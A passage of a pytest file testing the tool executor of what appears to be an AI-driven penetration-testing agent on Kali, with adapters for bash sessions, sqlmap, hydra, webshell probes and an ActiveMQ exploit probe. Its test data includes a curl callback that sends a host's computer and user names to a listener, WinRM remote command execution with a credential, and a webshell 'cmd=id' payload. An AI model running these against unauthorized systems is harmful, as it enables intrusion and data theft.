            stdout = "PWNED\n"
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "success"
    assert recorded["timeout"] == 7
    assert recorded["stdin"] is subprocess.DEVNULL
    assert recorded["input"] is None


def test_executor_uses_input_without_stdin_for_external_stdin_tools(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("httpx_probe")
    call = ToolCall(tool_id=tool.id, arguments={"urls_or_hosts": ["http://192.168.78.130:8161"], "probes": "-title"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    recorded: dict[str, Any] = {}

    def fake_run(*args: Any, **kwargs: Any) -> Any:
        recorded["stdin_present"] = "stdin" in kwargs
        recorded["stdin"] = kwargs.get("stdin")
        recorded["input"] = kwargs.get("input")

        class Result:
            returncode = 0
            stdout = '{"url":"http://192.168.78.130:8161","title":"probe"}\n'
            stderr = ""

        return Result()

    monkeypatch.setattr("agent.core.executor.shutil.which", lambda _binary: "/usr/bin/pd-httpx")
    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "success"
    assert recorded["stdin_present"] is False
    assert recorded["stdin"] is None
    assert recorded["input"] == "http://192.168.78.130:8161\n"
    assert "<stdin>" in output.command


def test_executor_external_subprocess_value_error_returns_tool_output(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("httpx_probe")
    call = ToolCall(tool_id=tool.id, arguments={"urls_or_hosts": ["http://192.168.78.130:8161"], "probes": "-title"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    monkeypatch.setattr("agent.core.executor.shutil.which", lambda _binary: "/usr/bin/pd-httpx")

    def fake_run(*_args: Any, **_kwargs: Any) -> Any:
        raise ValueError("stdin and input arguments may not both be used.")

    monkeypatch.setattr("agent.core.executor.subprocess.run", fake_run)

    output = executor.execute(tool, decision)

    assert output.status == "failed"
    assert output.returncode == 1
    assert "ValueError" in output.stderr
    assert "stdin and input arguments" in output.stderr


def test_executor_local_internal_runtime_error_returns_tool_output(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("kali_bash_exec")
    call = ToolCall(tool_id=tool.id, arguments={"command": "echo probe", "session_id": "broken"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)

    class BrokenManager:
        def exec(self, **_: Any) -> Any:
            raise RuntimeError("Kali bash session stdin is closed.")

    monkeypatch.setattr("agent.core.executor.bash_manager", lambda: BrokenManager())

    output = executor.execute(tool, decision)

    assert output.status == "failed"
    assert output.returncode == 1
    assert "RuntimeError" in output.stderr
    assert "stdin is closed" in output.stderr


def test_kali_bash_exec_explicit_cwd_keeps_run_dir_for_artifact_rewrite(
    tmp_path: Path, monkeypatch
) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("kali_bash_exec")
    artifact = store.run_dir / "evidence" / "proof.txt"
    artifact.parent.mkdir(parents=True, exist_ok=True)
    artifact.write_text("proof marker\n", encoding="utf-8")
    relative_uri = f"artifacts/runs/{store.run_dir.name}/evidence/proof.txt"
    recorded: dict[str, Any] = {}

    class FakeResult:
        status = "success"
        returncode = 0
        stdout = "proof marker"
        stderr = ""
        session = {"session_id": "default", "alive": True}
        job = {}

        def to_dict(self) -> dict[str, Any]:
            return {
                "status": self.status,
                "returncode": self.returncode,
                "stdout": self.stdout,
                "stderr": self.stderr,
                "session": self.session,
                "job": self.job,
            }

    class FakeManager:
        def exec(self, **kwargs: Any) -> FakeResult:
            recorded.update(kwargs)
            return FakeResult()

    monkeypatch.setattr("agent.core.executor.bash_manager", lambda: FakeManager())

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "command": f"grep proof {relative_uri}",
                    "cwd": str(tmp_path),
                },
            ),
        ),
    )

    assert output.status == "success"
    assert recorded["cwd"] == str(tmp_path)
    assert relative_uri not in recorded["command"]
    assert "/evidence/proof.txt" in recorded["command"].replace("\\", "/")


def test_kali_bash_tools_build_persistent_operator_shell_commands(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    exec_tool = registry.get("kali_bash_exec")
    status_tool = registry.get("kali_bash_status")
    kill_tool = registry.get("kali_bash_kill")

    output = executor.execute(
        exec_tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                exec_tool.id,
                {
                    "session_id": "l4-proof",
                    "cwd": ".",
                    "command": "python3 -m pip install pywinrm && python3 poc.py --password secret",
                    "background": True,
                },
            ),
        ),
    )
    status = executor.execute(
        status_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(status_tool.id, {"session_id": "l4-proof", "job_id": "job-1"})),
    )
    killed = executor.execute(
        kill_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(kill_tool.id, {"job_id": "job-1"})),
    )

    assert output.status == "dry_run"
    assert output.command[:3] == ("kali-bash", "exec", "--session")
    assert "l4-proof" in output.command
    assert "--background" in output.command
    assert "<redacted>" in output.command[-1]
    assert "secret" not in output.request_arguments["command"]
    assert status.command == ("kali-bash", "status", "--session", "l4-proof", "--job", "job-1")
    assert killed.command == ("kali-bash", "kill", "--job", "job-1")


def test_kali_bash_exec_normalizes_trailing_ampersand_listener_to_managed_background(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("kali_bash_exec")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"command": "python3 -m http.server 8080 &"}),
        ),
    )

    assert output.status == "dry_run"
    assert "--background" in output.command
    assert output.request_arguments["background"] is True
    assert output.request_arguments["command"] == "python3 -m http.server 8080"


def test_kali_bash_exec_materializes_complex_multiline_python_dash_c(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("kali_bash_exec")
    inline = """python3 -c '
import socket
fmt = struct.unpack('>q', b'12345678')[0]
print(f"proof {fmt}")
'"""

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"command": inline})),
    )

    generated = list((store.run_dir / "artifacts" / "generated-scripts").glob("inline-python-*.py"))
    assert output.status == "dry_run"
    assert generated
    assert "python3" in output.command[-1]
    assert str(generated[0]) in output.command[-1]
    assert "struct.unpack('>q'" in generated[0].read_text(encoding="utf-8")
    assert "materialized multiline interpreter command" in output.request_arguments["evidence_goal"]


def test_target_shell_command_materializes_multiline_python_dash_c(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("target_shell_command")
    inline = "python3 -c '\nprint(\"remote proof\")\n'"

    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"target": "192.168.78.130", "command": inline})),
    )

    generated = list((store.run_dir / "artifacts" / "generated-scripts").glob("inline-python-*.py"))
    assert output.status == "dry_run"
    assert generated
    assert str(generated[0]) in output.command[-1]


def test_kali_bash_exec_extends_short_timeout_for_dependency_setup(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False)
    tool = registry.get("kali_bash_exec")
    recorded: dict[str, Any] = {}

    class FakeResult:
        status = "success"
        returncode = 0
        stdout = "done"
        stderr = ""
        session = {"session_id": "default", "alive": True}
        job = {}
        terminated = False

        def to_dict(self) -> dict[str, Any]:
            return {
                "status": self.status,
                "returncode": self.returncode,
                "stdout": self.stdout,
                "stderr": self.stderr,
                "session": self.session,
                "job": self.job,
            }

    class FakeManager:
        def exec(self, **kwargs: Any) -> FakeResult:
            recorded.update(kwargs)
            return FakeResult()

    monkeypatch.setattr("agent.core.executor.bash_manager", lambda: FakeManager())

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"command": "git clone https://example.invalid/poc.git /tmp/poc", "timeout_seconds": 15}),
        ),
    )

    assert output.status == "success"
    assert recorded["timeout_seconds"] == 120
    assert output.request_arguments["timeout_seconds"] == 120


def test_kali_bash_exec_resolves_current_run_artifact_paths(tmp_path: Path, monkeypatch) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=False, registry=registry)
    tool = registry.get("kali_bash_exec")
    artifact = store.run_dir / "evidence" / "proof.txt"
    artifact.parent.mkdir(parents=True, exist_ok=True)
    artifact.write_text("proof marker\n", encoding="utf-8")
    relative_uri = f"artifacts/runs/{store.run_dir.name}/evidence/proof.txt"
    recorded: dict[str, Any] = {}

    class FakeResult:
        status = "success"
        returncode = 0
        stdout = "proof marker"
        stderr = ""
        session = {"session_id": "default", "alive": True}
        job = {}

        def to_dict(self) -> dict[str, Any]:
            return {
                "status": self.status,
                "returncode": self.returncode,
                "stdout": self.stdout,
                "stderr": self.stderr,
                "session": self.session,
                "job": self.job,
            }

    class FakeManager:
        def exec(self, **kwargs: Any) -> FakeResult:
            recorded.update(kwargs)
            return FakeResult()

    monkeypatch.setattr("agent.core.executor.bash_manager", lambda: FakeManager())

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"command": f"grep proof {relative_uri}"}),
        ),
    )

    assert output.status == "success"
    assert recorded["command"] == f"grep proof {store.run_dir.resolve()}/evidence/proof.txt"


def test_kali_bash_session_starts_detached_from_controlling_tty(tmp_path: Path, monkeypatch) -> None:
    from agent.integrations import kali_shell

    captured: dict[str, Any] = {}

    class FakeProcess:
        pid = 4321

        def __init__(self) -> None:
            self.stdin = None
            self.stdout = None
            self.stderr = None

        def poll(self) -> int | None:
            return None

    def fake_popen(*args: Any, **kwargs: Any) -> Any:
        captured["args"] = args
        captured["kwargs"] = kwargs
        return FakeProcess()

    monkeypatch.setattr(kali_shell.subprocess, "Popen", fake_popen)
    monkeypatch.setattr(kali_shell.time, "sleep", lambda *_args, **_kwargs: None)
    monkeypatch.setattr(kali_shell, "_select_shell", lambda: ["/bin/bash", "--noprofile", "--norc"])
    monkeypatch.setattr(kali_shell._BashSession, "_drain_queues", lambda self: None)
    monkeypatch.setattr(
        kali_shell._BashSession,
        "_write",
        lambda self, text: captured.setdefault("shell_command", text),
    )
    monkeypatch.setattr(
        kali_shell._BashSession,
        "_collect_until_marker",
        lambda self, marker, timeout_seconds: ("", "", f"{marker}:DONE:0:{Path.cwd().resolve()}", False),
    )

    manager = kali_shell.KaliBashManager()
    session = manager._sessions.get("detached")
    assert session is None
    manager.exec(
        session_id="detached",
        command="echo probe",
        cwd=None,
        env=None,
        stdin=None,
        timeout_seconds=1,
        background=False,
        log_dir=tmp_path,
    )

    kwargs = captured["kwargs"]
    assert kwargs["start_new_session"] is True
    assert kwargs["stdin"] == subprocess.PIPE
    assert kwargs["stdout"] == subprocess.PIPE
    assert kwargs["stderr"] == subprocess.PIPE
    assert kwargs["cwd"] == str(Path.cwd().resolve())
    assert kwargs["env"]["GIT_TERMINAL_PROMPT"] == "0"
    assert kwargs["env"]["PIP_NO_INPUT"] == "1"
    assert kwargs["env"]["DEBIAN_FRONTEND"] == "noninteractive"
    assert kwargs["env"]["PYTHONUNBUFFERED"] == "1"
    assert "--noprofile" in captured["args"][0]
    assert "-i" not in captured["args"][0]


def test_kali_bash_status_includes_log_excerpt(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    session_store = SessionStore(store.run_dir, store.run_id)
    session_store.write_kali_shell_state(
        {
            "kind": "exec",
            "session_id": "l4-proof",
            "job_id": "job-1",
            "session": {"session_id": "l4-proof", "cwd": str(tmp_path)},
            "job": {"job_id": "job-1", "pid": 1234, "log_path": str(tmp_path / "shell-jobs" / "job-1.log")},
            "summary": "kali_bash_exec success",
        }
    )
    (tmp_path / "shell-jobs").mkdir(parents=True, exist_ok=True)
    (tmp_path / "shell-jobs" / "job-1.log").write_text("Listening...\nGET /proof from 192.168.78.130\n", encoding="utf-8")
    executor = ToolExecutor(store, dry_run=False, session_store=session_store)
    status_tool = registry.get("kali_bash_status")

    output = executor.execute(
        status_tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(status_tool.id, {"session_id": "l4-proof"})),
    )

    assert output.status == "success"
    assert "GET /proof" in output.stdout
    findings = output.parsed_findings
    assert any(item.get("type") == "kali_bash_result" for item in findings)
    assert any(item.get("type") == "target_command_result" for item in findings)


def test_kali_bash_background_jobs_are_launched_detached(tmp_path: Path, monkeypatch) -> None:
    from agent.integrations import kali_shell

    captured: dict[str, Any] = {}

    class FakeProcess:
        pid = 4321

        def __init__(self) -> None:
            self.stdin = None
            self.stdout = None
            self.stderr = None

        def poll(self) -> int | None:
            return None

    def fake_popen(*args: Any, **kwargs: Any) -> Any:
        captured["args"] = args
        captured["kwargs"] = kwargs
        return FakeProcess()

    def fake_which(binary: str) -> str | None:
        mapping = {
            "bash": "/bin/bash",
            "setsid": "/usr/bin/setsid",
        }
        return mapping.get(binary)

    monkeypatch.setattr(kali_shell.subprocess, "Popen", fake_popen)
    monkeypatch.setattr(kali_shell.shutil, "which", fake_which)
    monkeypatch.setattr(kali_shell.time, "sleep", lambda *_args, **_kwargs: None)
    monkeypatch.setattr(kali_shell, "_select_shell", lambda: ["/bin/bash", "--noprofile", "--norc"])
    monkeypatch.setattr(kali_shell._BashSession, "_drain_queues", lambda self: None)

    def fake_write(self: Any, text: str) -> None:
        captured["shell_command"] = text

    monkeypatch.setattr(kali_shell._BashSession, "_write", fake_write)
    monkeypatch.setattr(
        kali_shell._BashSession,
        "_collect_until_marker",
        lambda self, marker, timeout_seconds: ("", "", f"{marker}:BG:9999:{Path.cwd().resolve()}:{tmp_path / 'job.log'}", False),
    )

    manager = kali_shell.KaliBashManager()
    result = manager.exec(
        session_id="listener",
        command="python3 -m http.server 8000",
        cwd=None,
        env=None,
        stdin=None,
        timeout_seconds=1,
        background=True,
        log_dir=tmp_path,
    )

    assert result.status == "success"
    assert "/usr/bin/setsid" in captured["shell_command"]
    assert "< /dev/null" in captured["shell_command"]
    assert "2>&1" in captured["shell_command"]


def test_target_shell_command_builds_scoped_verification_command(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("target_shell_command")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "target": "192.168.78.130",
                    "command": "netexec winrm 192.168.78.130 -u admin -p candidate:http_admin_admin -x whoami",
                },
            ),
        ),
    )
    chained = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"target": "192.168.78.130", "command": "netexec winrm 192.168.78.130 -x whoami; id"}),
        ),
    )
    destructive = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"target": "192.168.78.130", "command": "netexec winrm 192.168.78.130 -x shutdown"}),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:2] == ("sh", "-lc")
    assert "netexec winrm 192.168.78.130" in output.command[2]
    assert "<redacted>" in output.command[2]
    assert "<redacted>" in output.request_arguments["command"]
    assert "candidate:http_admin_admin" not in output.request_arguments["command"]
    assert chained.status == "dry_run"
    assert destructive.status == "dry_run"


def test_target_shell_command_normalizes_cmd_alias(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("target_shell_command")

    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"target": "192.168.78.130", "cmd": "curl -s http://192.168.78.130/proof.txt"}),
        ),
    )

    assert output.status == "dry_run"
    assert output.command == ("sh", "-lc", "curl -s http://192.168.78.130/proof.txt")
    assert output.request_arguments["command"] == "curl -s http://192.168.78.130/proof.txt"


def test_target_shell_command_allows_python_and_shell_style_command(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)
    tool = registry.get("target_shell_command")

    output = executor.execute(
        tool,
            PolicyDecision(
                Decision.ALLOW,
                ("test",),
                ToolCall(
                    tool.id,
                    {
                        "target": "192.168.78.130",
                        "command": "python3 -c 'print(\"probe 192.168.78.130\")' | head -n 1",
                    },
                ),
            ),
    )

    assert output.status == "dry_run"
    assert output.command[:2] == ("sh", "-lc")
    assert "python3" in output.command[2]


def test_searchsploit_lookup_uses_kali_compatible_arguments(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    tool = registry.get("searchsploit_lookup")
    call = ToolCall(tool_id=tool.id, arguments={"query": "Apache ActiveMQ 5.18.2"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command == ("searchsploit", "-s", "Apache ActiveMQ 5.18.2")
    assert "--colour" not in output.command


def test_httpx_probe_uses_stdin_target_feed(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    tool = registry.get("httpx_probe")
    call = ToolCall(tool_id=tool.id, arguments={"urls_or_hosts": ["http://192.168.78.130:8161"], "probes": "-title"})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[:4] == ("pd-httpx", "-silent", "-json", "-no-color")
    assert "<stdin>" in output.command


def test_executor_builds_python_probe_runner_from_repo_relative_path(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path)
    executor = ToolExecutor(store, dry_run=True)

    script = tmp_path / "probe.py"
    script.write_text("print('hello')\n", encoding="utf-8")

    tool = registry.get("python_probe_runner")
    call = ToolCall(tool_id=tool.id, arguments={"script_ref": str(script), "argv": ["--example"]})
    decision = PolicyDecision(Decision.ALLOW, ("test",), call)
    output = executor.execute(tool, decision)

    assert output.status == "dry_run"
    assert output.command[:2] == ("python3", str(script))


def test_python_probe_runner_resolves_current_run_artifact_script(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=True)
    script = store.run_dir / "artifacts" / "winrm_exec.py"
    script.parent.mkdir(parents=True, exist_ok=True)
    script.write_text("print('ok')\n", encoding="utf-8")

    tool = registry.get("python_probe_runner")
    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"script_ref": f"artifacts/runs/{store.run_id}/winrm_exec.py"}),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:2] == ("python3", str(script))


def test_python_probe_runner_prefers_current_run_artifact_over_project_artifacts_cwd(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=True)
    run_script = store.run_dir / "artifacts" / "same_name_probe.py"
    run_script.parent.mkdir(parents=True, exist_ok=True)
    run_script.write_text("print('run')\n", encoding="utf-8")
    project_artifacts = Path.cwd() / "artifacts"
    project_artifacts.mkdir(exist_ok=True)
    global_script = project_artifacts / "same_name_probe.py"
    original_global = global_script.read_text(encoding="utf-8", errors="replace") if global_script.exists() else None
    global_script.write_text("print('global')\n", encoding="utf-8")
    try:
        tool = registry.get("python_probe_runner")
        output = executor.execute(
            tool,
            PolicyDecision(
                Decision.ALLOW,
                ("test",),
                ToolCall(tool.id, {"script_ref": "same_name_probe.py", "cwd": str(project_artifacts)}),
            ),
        )
    finally:
        if original_global is None:
            global_script.unlink(missing_ok=True)
        else:
            global_script.write_text(original_global, encoding="utf-8")

    assert output.status == "dry_run"
    assert output.command[:2] == ("python3", str(run_script))


def test_python_probe_runner_marks_stderr_traceback_as_failed(tmp_path: Path, monkeypatch: Any) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=False)
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    if sys.platform.startswith("win"):
        shim = bin_dir / "python3.cmd"
        shim.write_text(
            "@echo off\r\n"
            "echo [-] No callback received\r\n"
            "echo Traceback ^(most recent call last^): 1>&2\r\n"
            "echo OSError: [Errno 98] Address already in use 1>&2\r\n"
            "exit /b 0\r\n",
            encoding="utf-8",
        )
    else:
        shim = bin_dir / "python3"
        shim.write_text(
            "#!/bin/sh\n"
            "printf '%s\\n' '[-] No callback received'\n"
            "printf '%s\\n' 'Traceback (most recent call last):' >&2\n"
            "printf '%s\\n' 'OSError: [Errno 98] Address already in use' >&2\n"
            "exit 0\n",
            encoding="utf-8",
        )
        shim.chmod(0o755)
    monkeypatch.setenv("PATH", f"{bin_dir}{os.pathsep}{os.environ.get('PATH', '')}")
    script = store.run_dir / "artifacts" / "stderr_traceback.py"
    script.parent.mkdir(parents=True, exist_ok=True)
    script.write_text(
        "import sys\n"
        "print('[-] No callback received')\n"
        "print('Traceback (most recent call last):', file=sys.stderr)\n"
        "print('OSError: [Errno 98] Address already in use', file=sys.stderr)\n",
        encoding="utf-8",
    )

    tool = registry.get("python_probe_runner")
    output = executor.execute(
        tool,
        PolicyDecision(Decision.ALLOW, ("test",), ToolCall(tool.id, {"script_ref": "stderr_traceback.py"})),
    )

    assert output.status == "failed"
    assert output.returncode == 0
    assert output.summary.startswith("python_probe_runner failed (script_traceback):")
    assert "STDERR:" in output.summary
    assert "Address already in use" in output.summary
    assert "No callback received" in output.summary


def test_python_probe_runner_resolves_current_run_non_artifact_script(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=True)
    script = store.run_dir / "exploit" / "send_exploit.py"
    script.parent.mkdir(parents=True, exist_ok=True)
    script.write_text("print('ok')\n", encoding="utf-8")

    tool = registry.get("python_probe_runner")
    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(tool.id, {"script_ref": f"artifacts/runs/{store.run_id}/exploit/send_exploit.py"}),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:2] == ("python3", str(script))


def test_activemq_openwire_command_probe_dry_run_builds_reviewed_script_command(tmp_path: Path) -> None:
    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    store = EvidenceStore(tmp_path / "runs")
    executor = ToolExecutor(store, dry_run=True)

    tool = registry.get("activemq_openwire_command_probe")
    output = executor.execute(
        tool,
        PolicyDecision(
            Decision.ALLOW,
            ("test",),
            ToolCall(
                tool.id,
                {
                    "rhost": "192.168.78.130",
                    "lhost": "192.168.78.129",
                    "script_path": "/tmp/amq46604_oob.py",
                    "cmd": "C:\\Windows\\System32\\curl.exe http://192.168.78.129:8000/l4-%COMPUTERNAME%-%USERNAME%",
                },
            ),
        ),
    )

    assert output.status == "dry_run"
    assert output.command[:6] == ("python3", "/tmp/amq46604_oob.py", "--rhost", "192.168.78.130", "--lhost", "192.168.78.129")
    assert "--cmd" in output.command


def test_chain_validation_tools_registered_and_built() -> None:
    from agent.core.executor import (
        _build_browser_verify,
        _build_hydra_wordlist_brute,
        _build_proxy_request,
        _build_webshell_probe,
    )

    registry = ToolRegistry.from_file("configs/shared/tool-registry.yaml")
    ids = {tool.id for tool in registry.list()}
    assert {"webshell_probe", "proxy_request", "browser_verify", "hydra_wordlist_brute"} <= ids

    shell_tool = registry.get("webshell_probe")
    shell_plan = _build_webshell_probe(
        shell_tool,
        {"url": "https://x.test/cmd.php", "method": "POST", "payload": "cmd=id"},
    )
    assert shell_plan.argv[0] == "curl"
    assert "--data" in shell_plan.argv

    proxy_tool = registry.get("proxy_request")
    proxy_plan = _build_proxy_request(
        proxy_tool,
        {"url": "https://x.test/", "proxy": "socks5://127.0.0.1:1080"},
    )
    assert "-x" in proxy_plan.argv
    assert "socks5://127.0.0.1:1080" in proxy_plan.argv

    browser_tool = registry.get("browser_verify")
    browser_plan = _build_browser_verify(browser_tool, {"url": "https://x.test/login"})
    # The adapter runs the helper with the active interpreter (venv on Kali)
    # so the project's playwright wheel (with bundled node driver) is used
    # instead of the broken system apt playwright.
    assert browser_plan.argv[0] == sys.executable
    assert "browser_verify.py" in browser_plan.argv[1]

    hydra_tool = registry.get("hydra_wordlist_brute")
    hydra_plan = _build_hydra_wordlist_brute(
        hydra_tool,
        {
            "target": "10.0.0.5",
            "service": "ssh",
            "user_list": "/tmp/users.txt",
            "pass_list": "/tmp/pass.txt",
        },
    )
    assert hydra_plan.argv[0] == "hydra"
    assert "-L" in hydra_plan.argv
    assert "/tmp/users.txt" in hydra_plan.argv


def test_sqlmap_adapter_accepts_authenticated_request_context() -> None:
    """The sqlmap adapter must express method/data/cookie/headers so the model
    can validate CSRF-protected authenticated forms instead of falling back to
    hand-written curl/bash."""
    import sys
    from pathlib import Path as P
    sys.path.insert(0, str(P(__file__).resolve().parents[2] / "agent"))
    from core.executor import _build_command_template
    from core.tool_discovery import REGISTRATION_TEMPLATES

    tool = REGISTRATION_TEMPLATES["sqlmap"]
    plan = _build_command_template(
        type("ToolSpec", (), {"id": "sqlmap_safe_probe", "binary": "sqlmap", "policy": tool["policy"]})(),
        {
            "url": "http://target/login.php",
            "method": "POST",
            "data": "username=admin&password=pass&user_token=abc",
            "cookie": "PHPSESSID=deadbeef; security=low",
            "headers": "X-Requested-With: XMLHttpRequest",
            "csrf_token_field": "user_token",
            "csrf_url": "http://target/login.php",
            "level": 1,
            "risk": 1,
        },
    )
    argv = plan.argv
    assert "--method" in argv and "POST" in argv
    assert "--data" in argv and "username=admin" in argv[argv.index("--data") + 1]
    assert "--cookie" in argv and "PHPSESSID=deadbeef" in argv[argv.index("--cookie") + 1]
    assert "--headers" in argv
    assert "--csrf-token" in argv and "user_token" in argv
    assert "--csrf-url" in argv and "http://target/login.php" in argv
    # cookie is redacted from display
    display = " ".join(plan.display_argv)
    assert "PHPSESSID=deadbeef" not in display


def test_sqlmap_adapter_accepts_headers_as_object() -> None:
    """Schema generators describe headers as an object; the template adapter
    must render it as sqlmap-compatible "Key: Value" newline-separated lines."""
    import sys
    from pathlib import Path as P
    sys.path.insert(0, str(P(__file__).resolve().parents[2] / "agent"))
    from core.executor import _build_command_template
    from core.tool_discovery import REGISTRATION_TEMPLATES

    tool = REGISTRATION_TEMPLATES["sqlmap"]
    plan = _build_command_template(
        type("ToolSpec", (), {"id": "sqlmap_safe_probe", "binary": "sqlmap", "policy": tool["policy"]})(),
        {
            "url": "http://target/login.php",
            "method": "POST",
            "data": "username=admin&password=pass&user_token=abc",
            "cookie": "PHPSESSID=deadbeef; security=low",
            "headers": {"X-Requested-With": "XMLHttpRequest", "Referer": "http://target/"},
            "level": 1,
            "risk": 1,
        },
    )
    argv = plan.argv
    header_idx = argv.index("--headers")
    header_value = argv[header_idx + 1]
    assert "X-Requested-With: XMLHttpRequest" in header_value
    assert "Referer: http://target/" in header_value
    display = " ".join(plan.display_argv)
    assert "PHPSESSID=deadbeef" not in display


def test_ffuf_and_nuclei_adapters_accept_headers_and_cookie() -> None:
    import sys
    from pathlib import Path as P
    sys.path.insert(0, str(P(__file__).resolve().parents[2] / "agent"))
    from core.executor import _build_ffuf_content_discovery, _build_nuclei_safe_templates

    ffuf = type("ToolSpec", (), {"id": "ffuf_content_discovery", "binary": "ffuf", "policy": {}})()
    ffuf_cmd = _build_ffuf_content_discovery(
        ffuf,
        {
            "url_template": "http://target/config/FUZZ",
            "wordlist": ["admin", "backup"],
            "method": "GET",
            "headers": "Authorization: Bearer x",
            "cookie": "session=abc",
        },
    )
    assert "-X" in ffuf_cmd and "GET" in ffuf_cmd
    assert "-H" in ffuf_cmd and "Authorization: Bearer x" in ffuf_cmd
    assert "-b" in ffuf_cmd and "session=abc" in ffuf_cmd

    nuclei = type("ToolSpec", (), {"id": "nuclei_safe_templates", "binary": "nuclei", "policy": {}})()
    nuclei_cmd = _build_nuclei_safe_templates(
        nuclei,
        {"target": "http://target", "headers": "X-Test: 1", "cookie": "session=abc"},
    )
    assert "-H" in nuclei_cmd and "X-Test: 1" in nuclei_cmd
